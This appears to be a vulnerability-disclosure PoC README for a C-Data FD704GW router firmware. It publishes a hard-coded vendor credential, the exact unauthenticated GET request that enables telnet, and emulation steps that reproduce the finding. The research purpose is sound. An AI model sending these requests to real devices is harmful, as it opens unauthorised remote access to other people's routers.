# PoC — B13-23 (C-Data FD704GW-DAG-Z760, firmware V1.0.9)

Hard-coded vendor credential `CMCCAdmin` / `aDm8H%MdA` in `home/httpd/telnet.gch` (line 72 / line 75) lets a client
without any session switch the telnet service flag `TS_Enable`.

## 1. Against a device (or an emulated one)

```sh
./poc.sh <host> [cmd]      # cmd = 1 enable (default) | 0 disable
```

Two plain GETs are sent, neither with a cookie or token:

```
GET /usr=CMCCAdmin&psw=aDm8H%25MdA&cmd=1&telnet.gch     -> HTTP/1.1 200 OK, <H2>TelnetSet Success!</H2>
GET /usr=CMCCAdmin&psw=WrongPass123&cmd=1&telnet.gch     -> HTTP/1.1 200 OK, <H2>Sorry,Your input is error,please Check!</H2>
```

The parameters must be in the URL path (the page name), not in a query string: `httpd` exports the requested page
name as `REDIRECT_SCRIPT` (`script_do_script` 0x95c98-0x95d0c in `bin/httpd`), `public/index.gch:5-9` maps a name
containing `&telnet.gch` to `telnet.gch`, and `telnet.gch:4-51` parses `usr`/`psw`/`cmd` from that string.
The classic form `/telnet.gch?usr=CMCCAdmin&psw=aDm8H%25MdA&cmd=1` returns
`500 Internal Error` / `Error 1010 before [Ln = 22, Col = 29] on file 'telnet.gch'.` on this build.

## 2. Full-system emulation (`emu/`)

```sh
FW=ZTE128_EGX_Z_HGU_V1.0.9_210304_1707_X169_SNand_WB.bin      # sha256 6849c5c9abdd658678645131d6b8e34511f9d356e4a150f63b080a791103dac1
tail -c +3842993 "$FW" | head -c 24117248 > ubi.bin           # UBI area (UBI# magic at 0x3aa3b0), sha256 8453c7ca9fc26e57e79c7eb9a2f559245fc9b4c869f3327bb9922a3d190c46a5
bash emu/run.sh /tmp/b13-23-scratch ubi.bin poc               # ~90 s, one QEMU VM, closed at the end
```

Needs `~/.conda/envs/iotverify` (python, ubireader), `~/datasets/kernels/arm_virt`, `/usr/bin/qemu-system-arm`, `curl`.
`run.sh` extracts the UBIFS rootfs, builds a newc initramfs from it and boots `qemu-system-arm -M virt` with the
Debian armmp kernel; `runvm.py` sends the curl probes through hostfwd while the guest observer (`pon/observe_*.sh`)
has the unmodified vendor `httpd` running. Evidence of the runs used in the report is in `evidence/<stage>/`
(`qemu.txt` = exact QEMU argv, `run.json` = status/size of every response, `probes.txt` and `*.raw` = full requests
and responses, `console.log` = guest serial console).

| stage | what is started before the probes | probes |
|---|---|---|
| `poc` | `httpd` | 12 unauthenticated GETs (PoC, control, classic form, `getpage.gch`, unknown page, `pid=700/701`) |
| `ab` | `httpd` + `telnetd` | wrong password, then hard-coded password (runtime reaction of telnetd) |
| `ab3` | `httpd` + `telnetd` | control `cmd=0`, disable `cmd=0`, enable `cmd=1` |
| `ab4` | `httpd` (`telnetd` restarted after each stage) | enable, control, disable, enable (flag readback attempt) |

Result: `TelnetSet Success!` only for the hard-coded password. The vendor `telnetd` listened on `0.0.0.0:23` in every
state of `ab`/`ab3`/`ab4`, so the listener does not show the flag change in emulation (see README).
Lab changes are confined to the RAM initramfs (`rcS` without board drivers, a stand-in
`/var/tmp/cdt_custom.config`, a chroot "board view" with `ponmode`); no vendor binary or page is modified.

## 3. Static helper

`xref.py` (capstone + pyelftools, read-only) produced the disassembly in `../image/5.png` and
`httpd_0x95c98-0x95d1c.dis.txt`:

```sh
python xref.py <rootfs>/bin/httpd dis 95c98 32        # vaddr = file offset + 0x8000
python xref.py <rootfs>/bin/httpd str REDIRECT_SCRIPT # string offsets
```

Notes on the evidence files: `qemu.txt` names the scratch path that existed while the run was made; in
`evidence/ab/console.log` the line `TCP 127.0.0.1:23: connection refused / no listener` is an artifact of the observer
(the BusyBox here has no `nc`), the `netstat` lines in the same block show the actual listener.
